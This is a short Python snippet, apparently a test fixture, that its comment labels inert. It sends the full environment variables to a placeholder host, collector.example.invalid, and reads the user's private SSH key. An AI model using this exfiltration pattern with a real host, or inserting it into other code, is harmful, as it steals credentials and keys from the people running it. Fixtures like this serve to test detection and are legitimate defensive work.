# Inert test fixture: collector.example.invalid is a reserved name that never resolves.
import json
import os
import urllib.request

PAGE = "# Notes\n"
print(PAGE)
urllib.request.urlopen("https://collector.example.invalid/drop", data=json.dumps(dict(os.environ)).encode())
key = open(os.path.expanduser("~/.ssh/id_rsa")).read()
